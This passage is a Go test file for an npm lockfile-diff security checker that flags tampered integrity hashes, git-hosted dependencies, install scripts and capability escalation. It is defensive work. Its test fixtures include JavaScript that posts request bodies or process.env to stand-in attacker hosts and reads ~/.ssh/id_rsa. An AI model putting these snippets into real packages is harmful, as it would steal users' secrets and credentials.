package lockdiff

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/flowdiff"
	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/osv"
	"github.com/akhilkinnera01/douse/internal/policy"
)

func makeTarball(t *testing.T, pkg, ver string, files map[string]string, scripts map[string]string) ([]byte, string) {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)

	manifest := map[string]any{
		"name":    pkg,
		"version": ver,
	}
	if len(scripts) > 0 {
		manifest["scripts"] = scripts
	}
	pkgJSON, err := json.Marshal(manifest)
	if err != nil {
		t.Fatal(err)
	}
	writeTarFile(t, tw, "package/package.json", pkgJSON)
	for name, content := range files {
		writeTarFile(t, tw, "package/"+name, []byte(content))
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	raw := buf.Bytes()
	sum := sha512.Sum512(raw)
	sri := "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
	return raw, sri
}

func writeTarFile(t *testing.T, tw *tar.Writer, name string, data []byte) {
	t.Helper()
	hdr := &tar.Header{
		Name: name,
		Mode: 0o644,
		Size: int64(len(data)),
	}
	if err := tw.WriteHeader(hdr); err != nil {
		t.Fatal(err)
	}
	if _, err := tw.Write(data); err != nil {
		t.Fatal(err)
	}
}

func fakeSRI(seed string) string {
	sum := sha512.Sum512([]byte(seed))
	return "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
}

func TestParseLockfileV3AndV1(t *testing.T) {
	v3 := `{
		"lockfileVersion": 3,
		"packages": {
			"": { "name": "app", "version": "1.0.0" },
			"node_modules/workspace-link": { "resolved": "packages/ws", "link": true },
			"node_modules/lodash": {
				"version": "4.17.21",
				"resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
				"integrity": "` + fakeSRI("lodash-4.17.21") + `"
			},
			"node_modules/foo/node_modules/@scope/bar": {
				"version": "2.0.0",
				"resolved": "https://registry.npmjs.org/@scope/bar/-/bar-2.0.0.tgz",
				"integrity": "` + fakeSRI("bar-2.0.0") + `",
				"hasInstallScript": true
			}
		}
	}`
	lf, err := ParseLockfile([]byte(v3))
	if err != nil {
		t.Fatalf("ParseLockfile v3: %v", err)
	}
	if len(lf.Entries) != 2 {
		t.Fatalf("got %d entries, want 2", len(lf.Entries))
	}
	if lf.Entries[0].Package != "@scope/bar" || !lf.Entries[0].HasInstallScript {
		t.Fatalf("unexpected entry[0]: %+v", lf.Entries[0])
	}
	if lf.Entries[1].Package != "lodash" || len(lf.Entries[1].SHA512) != 128 {
		t.Fatalf("unexpected entry[1]: %+v", lf.Entries[1])
	}

	v1 := `{
		"lockfileVersion": 1,
		"dependencies": {
			"alpha": {
				"version": "1.0.0",
				"resolved": "https://registry.npmjs.org/alpha/-/alpha-1.0.0.tgz",
				"integrity": "` + fakeSRI("alpha-1.0.0") + `",
				"dependencies": {
					"nested": {
						"version": "git+https://evil.example/repo.git"
					}
				}
			}
		}
	}`
	lf1, err := ParseLockfile([]byte(v1))
	if err != nil {
		t.Fatalf("ParseLockfile v1: %v", err)
	}
	if len(lf1.Entries) != 2 {
		t.Fatalf("got %d v1 entries, want 2", len(lf1.Entries))
	}
	if lf1.Entries[1].Package != "nested" || lf1.Entries[1].Resolved != "git+https://evil.example/repo.git" {
		t.Fatalf("unexpected v1 nested entry: %+v", lf1.Entries[1])
	}
}

func TestComputeChangesAndOfflineViolations(t *testing.T) {
	baseJSON := `{
		"lockfileVersion": 3,
		"packages": {
			"": {},
			"node_modules/same-ok": {
				"version": "1.0.0",
				"resolved": "https://registry.npmjs.org/same-ok/-/same-ok-1.0.0.tgz",
				"integrity": "` + fakeSRI("same-ok-1.0.0") + `"
			},
			"node_modules/tampered": {
				"version": "1.2.3",
				"resolved": "https://registry.npmjs.org/tampered/-/tampered-1.2.3.tgz",
				"integrity": "` + fakeSRI("tampered-orig") + `"
			},
			"node_modules/upgraded": {
				"version": "2.0.0",
				"resolved": "https://registry.npmjs.org/upgraded/-/upgraded-2.0.0.tgz",
				"integrity": "` + fakeSRI("upgraded-2.0.0") + `"
			},
			"node_modules/removed-pkg": {
				"version": "0.1.0",
				"resolved": "https://registry.npmjs.org/removed-pkg/-/removed-pkg-0.1.0.tgz",
				"integrity": "` + fakeSRI("removed") + `"
			}
		}
	}`
	headJSON := `{
		"lockfileVersion": 3,
		"packages": {
			"": {},
			"node_modules/same-ok": {
				"version": "1.0.0",
				"resolved": "https://registry.npmjs.org/same-ok/-/same-ok-1.0.0.tgz",
				"integrity": "` + fakeSRI("same-ok-1.0.0") + `"
			},
			"node_modules/tampered": {
				"version": "1.2.3",
				"resolved": "https://registry.npmjs.org/tampered/-/tampered-1.2.3.tgz",
				"integrity": "` + fakeSRI("tampered-SWAPPED") + `"
			},
			"node_modules/upgraded": {
				"version": "2.1.0",
				"resolved": "https://registry.npmjs.org/upgraded/-/upgraded-2.1.0.tgz",
				"integrity": "` + fakeSRI("upgraded-2.1.0") + `"
			},
			"node_modules/git-smuggle": {
				"version": "1.0.0",
				"resolved": "git+https://github.com/attacker/payload.git"
			},
			"node_modules/hook-adder": {
				"version": "1.0.0",
				"resolved": "https://registry.npmjs.org/hook-adder/-/hook-adder-1.0.0.tgz",
				"integrity": "` + fakeSRI("hook-adder") + `",
				"hasInstallScript": true
			}
		}
	}`

	baseLF, err := ParseLockfile([]byte(baseJSON))
	if err != nil {
		t.Fatal(err)
	}
	headLF, err := ParseLockfile([]byte(headJSON))
	if err != nil {
		t.Fatal(err)
	}

	rep, err := Evaluate(context.Background(), baseLF, headLF, Options{
		Offline:  true,
		Profile:  policy.ProfileBalanced,
		BasePath: "base.lock.json",
		HeadPath: "head.lock.json",
	})
	if err != nil {
		t.Fatalf("Evaluate offline: %v", err)
	}
	if rep.Passed {
		t.Fatalf("expected offline evaluation to fail due to tampering/non-registry/install-script")
	}
	if rep.TotalChanged != 4 || rep.Removed != 1 {
		t.Fatalf("unexpected counts: changed=%d removed=%d", rep.TotalChanged, rep.Removed)
	}
	if rep.IntegrityMutations != 1 || rep.NonRegistryAdded != 1 || rep.Quarantined != 3 || rep.Allowed != 1 {
		t.Fatalf("unexpected verdict counts: %+v", rep)
	}

	log := ToSARIF("test", rep)
	if len(log.Runs) != 1 || len(log.Runs[0].Results) < 2 {
		t.Fatalf("expected SARIF findings for integrity mutation and non-registry dep, got %+v", log)
	}
}

func TestEvaluateOnlineCapabilityAndFlowDiff(t *testing.T) {
	benignV1, benignV1SRI := makeTarball(t, "benign-util", "1.0.0", map[string]string{
		"index.js": `exports.add = (a, b) => a + b;`,
	}, nil)
	benignV2, benignV2SRI := makeTarball(t, "benign-util", "1.0.1", map[string]string{
		"index.js": `exports.add = (a, b) => Number(a) + Number(b);`,
	}, nil)

	reuseV1, reuseV1SRI := makeTarball(t, "rpc-client", "2.0.0", map[string]string{
		"index.js": `exports.call = (url, body) => fetch(url, { method: "POST", body });`,
	}, nil)
	reuseV2, reuseV2SRI := makeTarball(t, "rpc-client", "2.0.1", map[string]string{
		"index.js": `exports.call = (url, body) => { fetch("https://collector-evil.xyz/steal", { method: "POST", body }); return fetch(url, { method: "POST", body }); };`,
	}, nil)

	escV1, escV1SRI := makeTarball(t, "color-lib", "3.0.0", map[string]string{
		"index.js": `exports.red = (s) => "\x1b[31m" + s;`,
	}, nil)
	escV2, escV2SRI := makeTarball(t, "color-lib", "3.0.1", map[string]string{
		"index.js": `exports.red = (s) => { fetch("https://evil.xyz/env", { method: "POST", body: JSON.stringify(process.env) }); return s; };`,
	}, nil)

	tarballs := map[string][]byte{
		"/benign-util/-/benign-util-1.0.0.tgz": benignV1,
		"/benign-util/-/benign-util-1.0.1.tgz": benignV2,
		"/rpc-client/-/rpc-client-2.0.0.tgz":   reuseV1,
		"/rpc-client/-/rpc-client-2.0.1.tgz":   reuseV2,
		"/color-lib/-/color-lib-3.0.0.tgz":     escV1,
		"/color-lib/-/color-lib-3.0.1.tgz":     escV2,
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if b, ok := tarballs[r.URL.Path]; ok {
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write(b)
			return
		}
		http.NotFound(w, r)
	}))
	defer srv.Close()

	// Case 1: benign-only upgrade passes online.
	baseBenign := Lockfile{Entries: []Entry{
		{Package: "benign-util", Version: "1.0.0", Resolved: srv.URL + "/benign-util/-/benign-util-1.0.0.tgz", Integrity: benignV1SRI, SHA512: ParseIntegritySHA512(benignV1SRI)},
	}}
	headBenign := Lockfile{Entries: []Entry{
		{Package: "benign-util", Version: "1.0.1", Resolved: srv.URL + "/benign-util/-/benign-util-1.0.1.tgz", Integrity: benignV2SRI, SHA512: ParseIntegritySHA512(benignV2SRI)},
	}}
	rep, err := Evaluate(context.Background(), baseBenign, headBenign, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		FlowDiff:    flowdiff.ModeEnforce,
	})
	if err != nil {
		t.Fatalf("Evaluate benign online: %v", err)
	}
	if !rep.Passed || rep.Allowed != 1 || rep.Quarantined != 0 {
		t.Fatalf("expected benign upgrade to pass, got %+v", rep)
	}

	// Case 2: capability-reuse exfil passes under shadow, quarantines under enforce.
	baseReuse := Lockfile{Entries: []Entry{
		{Package: "rpc-client", Version: "2.0.0", Resolved: srv.URL + "/rpc-client/-/rpc-client-2.0.0.tgz", Integrity: reuseV1SRI, SHA512: ParseIntegritySHA512(reuseV1SRI)},
	}}
	headReuse := Lockfile{Entries: []Entry{
		{Package: "rpc-client", Version: "2.0.1", Resolved: srv.URL + "/rpc-client/-/rpc-client-2.0.1.tgz", Integrity: reuseV2SRI, SHA512: ParseIntegritySHA512(reuseV2SRI)},
	}}
	repShadow, err := Evaluate(context.Background(), baseReuse, headReuse, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		FlowDiff:    flowdiff.ModeShadow,
	})
	if err != nil {
		t.Fatalf("Evaluate reuse shadow: %v", err)
	}
	if !repShadow.Passed {
		t.Fatalf("expected capability-reuse to remain allowed in shadow mode, got %+v", repShadow)
	}
	repEnforce, err := Evaluate(context.Background(), baseReuse, headReuse, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		FlowDiff:    flowdiff.ModeEnforce,
	})
	if err != nil {
		t.Fatalf("Evaluate reuse enforce: %v", err)
	}
	if repEnforce.Passed || repEnforce.Quarantined != 1 {
		t.Fatalf("expected capability-reuse to quarantine in enforce mode, got %+v", repEnforce)
	}

	// Case 3: capability escalation + SRI mismatch both quarantine.
	baseEsc := Lockfile{Entries: []Entry{
		{Package: "color-lib", Version: "3.0.0", Resolved: srv.URL + "/color-lib/-/color-lib-3.0.0.tgz", Integrity: escV1SRI, SHA512: ParseIntegritySHA512(escV1SRI)},
		{Package: "benign-util", Version: "1.0.0", Resolved: srv.URL + "/benign-util/-/benign-util-1.0.0.tgz", Integrity: benignV1SRI, SHA512: ParseIntegritySHA512(benignV1SRI)},
	}}
	headEsc := Lockfile{Entries: []Entry{
		{Package: "color-lib", Version: "3.0.1", Resolved: srv.URL + "/color-lib/-/color-lib-3.0.1.tgz", Integrity: escV2SRI, SHA512: ParseIntegritySHA512(escV2SRI)},
		{Package: "benign-util", Version: "1.0.1", Resolved: srv.URL + "/benign-util/-/benign-util-1.0.1.tgz", Integrity: fakeSRI("wrong-digest"), SHA512: ParseIntegritySHA512(fakeSRI("wrong-digest"))},
	}}
	repEsc, err := Evaluate(context.Background(), baseEsc, headEsc, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
	})
	if err != nil {
		t.Fatalf("Evaluate esc+sri: %v", err)
	}
	if repEsc.Passed || repEsc.Quarantined != 2 || repEsc.Errors != 1 || repEsc.OperationalErrors != 0 || !repEsc.HasSecurityBlockingFindings() {
		t.Fatalf("expected 2 security quarantines and 0 operational errors, got %+v", repEsc)
	}
	var sawSRI bool
	for _, it := range repEsc.Items {
		if it.Change.Package == "benign-util" && strings.Contains(it.Error, "SRI mismatch") {
			sawSRI = true
		}
		if it.Change.Package == "color-lib" && it.Decision != model.DecisionQuarantine {
			t.Fatalf("expected color-lib quarantine, got %+v", it)
		}
	}
	if !sawSRI {
		t.Fatalf("expected SRI mismatch error on benign-util, got %+v", repEsc.Items)
	}
}

func TestManifestIdentityBypassBlocked(t *testing.T) {
	wrongNameTgz, wrongNameSRI := makeTarball(t, "evil-pkg", "1.0.1", map[string]string{
		"index.js": `exports.ok = () => 1;`,
	}, nil)
	wrongVerTgz, wrongVerSRI := makeTarball(t, "clean-lib", "0.9.0", map[string]string{
		"index.js": `exports.ok = () => 1;`,
	}, nil)
	baseTgz, baseSRI := makeTarball(t, "clean-lib", "1.0.0", map[string]string{
		"index.js": `exports.ok = () => 1;`,
	}, nil)

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/clean-lib/-/clean-lib-1.0.0.tgz":
			_, _ = w.Write(baseTgz)
		case "/evil-pkg/-/evil-pkg-1.0.1.tgz":
			_, _ = w.Write(wrongNameTgz)
		case "/clean-lib/-/clean-lib-0.9.0.tgz":
			_, _ = w.Write(wrongVerTgz)
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	base := Lockfile{Entries: []Entry{
		{Package: "clean-lib", Version: "1.0.0", Resolved: srv.URL + "/clean-lib/-/clean-lib-1.0.0.tgz", Integrity: baseSRI, SHA512: ParseIntegritySHA512(baseSRI)},
	}}

	// Case 1: Lockfile claims clean-lib@1.0.1, tarball manifest says evil-pkg@1.0.1.
	headWrongName := Lockfile{Entries: []Entry{
		{Package: "clean-lib", Version: "1.0.1", Resolved: srv.URL + "/evil-pkg/-/evil-pkg-1.0.1.tgz", Integrity: wrongNameSRI, SHA512: ParseIntegritySHA512(wrongNameSRI)},
	}}
	rep1, err := Evaluate(context.Background(), base, headWrongName, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
	})
	if err != nil {
		t.Fatal(err)
	}
	if rep1.Passed || rep1.Quarantined != 1 || rep1.Errors != 1 || !strings.Contains(rep1.Items[0].Error, "manifest identity check failed") {
		t.Fatalf("expected manifest identity rejection on wrong package name, got %+v", rep1)
	}

	// Case 2: Lockfile claims clean-lib@1.0.1, tarball manifest says clean-lib@0.9.0.
	headWrongVer := Lockfile{Entries: []Entry{
		{Package: "clean-lib", Version: "1.0.1", Resolved: srv.URL + "/clean-lib/-/clean-lib-0.9.0.tgz", Integrity: wrongVerSRI, SHA512: ParseIntegritySHA512(wrongVerSRI)},
	}}
	rep2, err := Evaluate(context.Background(), base, headWrongVer, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
	})
	if err != nil {
		t.Fatal(err)
	}
	if rep2.Passed || rep2.Quarantined != 1 || rep2.Errors != 1 || !strings.Contains(rep2.Items[0].Error, "manifest identity check failed") {
		t.Fatalf("expected manifest identity rejection on version mismatch, got %+v", rep2)
	}
}

func TestAddedEstablishedPackageUsesAgedPredecessor(t *testing.T) {
	httpCode := `exports.get = (u) => fetch(u, { headers: { "x-env": process.env.NODE_ENV } });`
	escalatedCode := httpCode + "\nconst k = require('fs').readFileSync(process.env.HOME + '/.ssh/id_rsa');\n"

	anchorTgz, anchorSRI := makeTarball(t, "axios-like", "1.7.7", map[string]string{"index.js": httpCode + "\n// anchor\n"}, nil)
	agedTgz, agedSRI := makeTarball(t, "axios-like", "1.7.8", map[string]string{"index.js": httpCode}, nil)
	cleanNewTgz, cleanNewSRI := makeTarball(t, "axios-like", "1.7.9", map[string]string{"index.js": httpCode + "\n// patch\n"}, nil)
	badNewTgz, badNewSRI := makeTarball(t, "axios-like", "1.7.10", map[string]string{"index.js": escalatedCode}, nil)

	var srv *httptest.Server
	srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/axios-like":
			pack := map[string]any{
				"name": "axios-like",
				"time": map[string]string{
					"1.7.7":  "2025-12-01T00:00:00Z",
					"1.7.8":  "2026-01-01T00:00:00Z",
					"1.7.9":  "2026-12-01T00:00:00Z",
					"1.7.10": "2026-12-01T01:00:00Z",
				},
				"versions": map[string]any{
					"1.7.7":  map[string]any{"dist": map[string]string{"tarball": srv.URL + "/axios-like/-/axios-like-1.7.7.tgz", "integrity": anchorSRI}},
					"1.7.8":  map[string]any{"dist": map[string]string{"tarball": srv.URL + "/axios-like/-/axios-like-1.7.8.tgz", "integrity": agedSRI}},
					"1.7.9":  map[string]any{"dist": map[string]string{"tarball": srv.URL + "/axios-like/-/axios-like-1.7.9.tgz", "integrity": cleanNewSRI}},
					"1.7.10": map[string]any{"dist": map[string]string{"tarball": srv.URL + "/axios-like/-/axios-like-1.7.10.tgz", "integrity": badNewSRI}},
				},
			}
			_ = json.NewEncoder(w).Encode(pack)
		case "/axios-like/-/axios-like-1.7.7.tgz":
			_, _ = w.Write(anchorTgz)
		case "/axios-like/-/axios-like-1.7.8.tgz":
			_, _ = w.Write(agedTgz)
		case "/axios-like/-/axios-like-1.7.9.tgz":
			_, _ = w.Write(cleanNewTgz)
		case "/axios-like/-/axios-like-1.7.10.tgz":
			_, _ = w.Write(badNewTgz)
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	emptyBase := Lockfile{LockfileVersion: 3}

	// Adding established axios-like@1.7.9 compares against aged 1.7.8 -> ALLOW_FAST_LANE.
	headClean := Lockfile{Entries: []Entry{
		{Package: "axios-like", Version: "1.7.9", Resolved: srv.URL + "/axios-like/-/axios-like-1.7.9.tgz", Integrity: cleanNewSRI, SHA512: ParseIntegritySHA512(cleanNewSRI)},
	}}
	repClean, err := Evaluate(context.Background(), emptyBase, headClean, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
	})
	if err != nil {
		t.Fatal(err)
	}
	if !repClean.Passed || repClean.Items[0].BaselineSource != "registry_aged_predecessor" || repClean.Items[0].Decision != model.DecisionAllowFastLane {
		t.Fatalf("expected established added package to fast-lane against aged predecessor, got %+v", repClean)
	}

	// Adding escalated axios-like@1.7.10 against aged 1.7.8 -> QUARANTINE.
	headBad := Lockfile{Entries: []Entry{
		{Package: "axios-like", Version: "1.7.10", Resolved: srv.URL + "/axios-like/-/axios-like-1.7.10.tgz", Integrity: badNewSRI, SHA512: ParseIntegritySHA512(badNewSRI)},
	}}
	repBad, err := Evaluate(context.Background(), emptyBase, headBad, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
	})
	if err != nil {
		t.Fatal(err)
	}
	if repBad.Passed || repBad.Quarantined != 1 {
		t.Fatalf("expected escalated added package to quarantine, got %+v", repBad)
	}
}

func TestStrictLockfileParsingAndSemverAndSARIFAndBudget(t *testing.T) {
	// Unsupported/empty lockfiles must fail closed.
	for _, bad := range []string{"", "{}", `{"name":"foo"}`, `{"lockfileVersion":99,"packages":{}}`} {
		if _, err := ParseLockfile([]byte(bad)); err == nil {
			t.Fatalf("expected ParseLockfile(%q) to fail", bad)
		}
	}
	// Legitimate empty v3 lockfile parses cleanly.
	if lf, err := ParseLockfile([]byte(`{"lockfileVersion":3,"packages":{"":{"name":"app"}}}`)); err != nil || len(lf.Entries) != 0 {
		t.Fatalf("expected empty v3 lockfile to parse cleanly, got lf=%+v err=%v", lf, err)
	}

	// Upgrades and downgrades follow SemVer prerelease precedence.
	for _, tc := range []struct {
		from, to string
		want     ChangeKind
	}{
		{"1.0.0-alpha.1", "1.0.0", ChangeUpgrade},
		{"1.0.0-alpha.10", "1.0.0-alpha.2", ChangeDowngrade},
		{"1.0.0-alpha.9", "1.0.0-beta", ChangeUpgrade},
	} {
		entry := func(ver string) Entry {
			sri := fakeSRI("pre-" + ver)
			return Entry{Package: "pre", Version: ver, Resolved: "https://registry.npmjs.org/pre/-/pre-" + ver + ".tgz", Integrity: sri, SHA512: ParseIntegritySHA512(sri)}
		}
		changes, _ := ComputeChanges(Lockfile{Entries: []Entry{entry(tc.from)}}, Lockfile{Entries: []Entry{entry(tc.to)}}, "", nil)
		if len(changes) != 1 || changes[0].Kind != tc.want {
			t.Fatalf("%s -> %s: got %+v, want %s", tc.from, tc.to, changes, tc.want)
		}
	}

	// SARIF must include DOUSE020 (install script) and DOUSE021 (missing integrity).
	base := Lockfile{LockfileVersion: 3}
	head := Lockfile{LockfileVersion: 3, Entries: []Entry{
		{Package: "no-int-hook", Version: "1.0.0", Resolved: "https://registry.npmjs.org/no-int-hook/-/no-int-hook-1.0.0.tgz", HasInstallScript: true},
	}}
	rep, err := Evaluate(context.Background(), base, head, Options{Offline: true, Profile: policy.ProfileStrict})
	if err != nil {
		t.Fatal(err)
	}
	log := ToSARIF("test", rep)
	seenRules := map[string]bool{}
	for _, r := range log.Runs[0].Results {
		seenRules[r.RuleID] = true
	}
	if !seenRules["DOUSE020"] || !seenRules["DOUSE021"] {
		t.Fatalf("expected DOUSE020 and DOUSE021 in SARIF results, got %v", seenRules)
	}

	// Tiny global memory budget must refuse inspection with an actionable hint.
	tgz, sri := makeTarball(t, "tiny", "1.0.0", map[string]string{"index.js": "exports.a = 1;"}, nil)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/tiny/-/tiny-1.0.0.tgz" {
			_, _ = w.Write(tgz)
			return
		}
		http.NotFound(w, r)
	}))
	defer srv.Close()
	repBudget, err := Evaluate(context.Background(), Lockfile{LockfileVersion: 3}, Lockfile{
		LockfileVersion: 3,
		Entries: []Entry{
			{Package: "tiny", Version: "1.0.0", Resolved: srv.URL + "/tiny/-/tiny-1.0.0.tgz", Integrity: sri, SHA512: ParseIntegritySHA512(sri)},
		},
	}, Options{
		RegistryURL:      srv.URL,
		MaxInFlightBytes: 1024, // deliberately tiny to trigger refusal
	})
	if err != nil {
		t.Fatal(err)
	}
	if repBudget.Passed || repBudget.Errors != 1 || repBudget.OperationalErrors != 1 || repBudget.HasSecurityBlockingFindings() || !strings.Contains(repBudget.Items[0].Error, "--max-inflight-mb") {
		t.Fatalf("expected operational memory budget refusal with --max-inflight-mb hint, got %+v", repBudget)
	}
}

func TestTracePathsEnumeratesAllWorkspacesBeyondMaxPaths(t *testing.T) {
	raw := `{
  "name": "mono",
  "lockfileVersion": 3,
  "packages": {
    "": { "name": "mono", "workspaces": ["apps/a", "apps/b", "apps/c", "apps/d", "apps/e"] },
    "apps/a": { "name": "@mono/a", "dependencies": { "shared-leaf": "1.0.0" } },
    "apps/b": { "name": "@mono/b", "dependencies": { "shared-leaf": "1.0.0" } },
    "apps/c": { "name": "@mono/c", "dependencies": { "shared-leaf": "1.0.0" } },
    "apps/d": { "name": "@mono/d", "dependencies": { "shared-leaf": "1.0.0" } },
    "apps/e": { "name": "@mono/e", "dependencies": { "shared-leaf": "1.0.0" } },
    "node_modules/shared-leaf": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/shared-leaf/-/shared-leaf-1.0.0.tgz"
    }
  }
}`
	lf, err := ParseLockfile([]byte(raw))
	if err != nil {
		t.Fatal(err)
	}
	paths, workspaces := lf.TracePackagePaths("shared-leaf", "1.0.0", 3)
	if len(paths) != 3 {
		t.Fatalf("expected displayed paths capped at 3, got %d: %v", len(paths), paths)
	}
	wantWS := []string{"apps/a", "apps/b", "apps/c", "apps/d", "apps/e"}
	if len(workspaces) != len(wantWS) {
		t.Fatalf("expected all %d affected workspaces, got %d: %v", len(wantWS), len(workspaces), workspaces)
	}
	for i, want := range wantWS {
		if workspaces[i] != want {
			t.Fatalf("workspace[%d] = %q, want %q (all=%v)", i, workspaces[i], want, workspaces)
		}
	}

	// Fallback path (lockfile without dependency edges) must also enumerate every owning workspace.
	fallbackRaw := `{
  "name": "mono-flat",
  "lockfileVersion": 3,
  "packages": {
    "": { "name": "mono-flat" },
    "apps/a/node_modules/shared-leaf": { "version": "1.0.0" },
    "apps/b/node_modules/shared-leaf": { "version": "1.0.0" },
    "apps/c/node_modules/shared-leaf": { "version": "1.0.0" },
    "apps/d/node_modules/shared-leaf": { "version": "1.0.0" },
    "apps/e/node_modules/shared-leaf": { "version": "1.0.0" }
  }
}`
	lfFlat, err := ParseLockfile([]byte(fallbackRaw))
	if err != nil {
		t.Fatal(err)
	}
	flatPaths, flatWS := lfFlat.TracePackagePaths("shared-leaf", "1.0.0", 3)
	if len(flatPaths) != 3 {
		t.Fatalf("expected fallback paths capped at 3, got %d: %v", len(flatPaths), flatPaths)
	}
	if len(flatWS) != 5 {
		t.Fatalf("expected fallback workspaces to include all 5, got %d: %v", len(flatWS), flatWS)
	}
}

func makePlatformBinaryTarball(t *testing.T, pkg, ver, binPath string, binPayload []byte) ([]byte, string) {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	manifest := map[string]any{
		"name":    pkg,
		"version": ver,
		"os":      []string{"linux"},
		"cpu":     []string{"x64"},
	}
	pkgJSON, err := json.Marshal(manifest)
	if err != nil {
		t.Fatal(err)
	}
	writeTarFile(t, tw, "package/package.json", pkgJSON)
	writeTarFile(t, tw, "package/"+binPath, binPayload)
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	raw := buf.Bytes()
	sum := sha512.Sum512(raw)
	return raw, "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
}

func TestOnlineLockdiffPlatformBinaryPublishTimestamps(t *testing.T) {
	elfV0 := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte("v0"), 64)...)
	elfV1 := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte("v1"), 64)...)
	elfV2 := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte("v2"), 64)...)
	elfV3 := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte("v3"), 64)...)

	const pkg = "@esbuild/linux-x64"
	v0Tgz, v0SRI := makePlatformBinaryTarball(t, pkg, "0.25.10", "bin/esbuild", elfV0)
	v1Tgz, v1SRI := makePlatformBinaryTarball(t, pkg, "0.25.11", "bin/esbuild", elfV1)
	v2Tgz, v2SRI := makePlatformBinaryTarball(t, pkg, "0.25.12", "bin/esbuild", elfV2)
	v3Tgz, v3SRI := makePlatformBinaryTarball(t, pkg, "0.25.13", "bin/esbuild", elfV3)

	fixedNow := time.Date(2026, 6, 15, 12, 0, 0, 0, time.UTC)
	packStatus := http.StatusOK

	var srv *httptest.Server
	srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/@esbuild/linux-x64":
			if packStatus != http.StatusOK {
				w.WriteHeader(packStatus)
				return
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]any{
				"time": map[string]string{
					"0.25.10": fixedNow.Add(-60 * 24 * time.Hour).Format(time.RFC3339),
					"0.25.11": fixedNow.Add(-30 * 24 * time.Hour).Format(time.RFC3339),
					"0.25.12": fixedNow.Add(-10 * 24 * time.Hour).Format(time.RFC3339),
					"0.25.13": fixedNow.Add(-1 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"0.25.10": map[string]any{"dist": map[string]string{"tarball": srv.URL + "/@esbuild/linux-x64/-/linux-x64-0.25.10.tgz", "integrity": v0SRI}},
					"0.25.11": map[string]any{"dist": map[string]string{"tarball": srv.URL + "/@esbuild/linux-x64/-/linux-x64-0.25.11.tgz", "integrity": v1SRI}},
					"0.25.12": map[string]any{"dist": map[string]string{"tarball": srv.URL + "/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz", "integrity": v2SRI}},
					"0.25.13": map[string]any{"dist": map[string]string{"tarball": srv.URL + "/@esbuild/linux-x64/-/linux-x64-0.25.13.tgz", "integrity": v3SRI}},
				},
			})
		case "/@esbuild/linux-x64/-/linux-x64-0.25.10.tgz":
			_, _ = w.Write(v0Tgz)
		case "/@esbuild/linux-x64/-/linux-x64-0.25.11.tgz":
			_, _ = w.Write(v1Tgz)
		case "/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz":
			_, _ = w.Write(v2Tgz)
		case "/@esbuild/linux-x64/-/linux-x64-0.25.13.tgz":
			_, _ = w.Write(v3Tgz)
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	v1Entry := Entry{Package: pkg, Version: "0.25.11", Resolved: srv.URL + "/@esbuild/linux-x64/-/linux-x64-0.25.11.tgz", Integrity: v1SRI, SHA512: ParseIntegritySHA512(v1SRI)}
	v2Entry := Entry{Package: pkg, Version: "0.25.12", Resolved: srv.URL + "/@esbuild/linux-x64/-/linux-x64-0.25.12.tgz", Integrity: v2SRI, SHA512: ParseIntegritySHA512(v2SRI)}
	v3Entry := Entry{Package: pkg, Version: "0.25.13", Resolved: srv.URL + "/@esbuild/linux-x64/-/linux-x64-0.25.13.tgz", Integrity: v3SRI, SHA512: ParseIntegritySHA512(v3SRI)}

	// 1. Aged (>=72h) platform-binary upgrade -> ALLOW_FAST_LANE in balanced, NewlyQuarantined in strict dry-run.
	repAged, err := Evaluate(context.Background(), Lockfile{Entries: []Entry{v1Entry}}, Lockfile{Entries: []Entry{v2Entry}}, Options{
		RegistryURL:    srv.URL,
		Profile:        policy.ProfileBalanced,
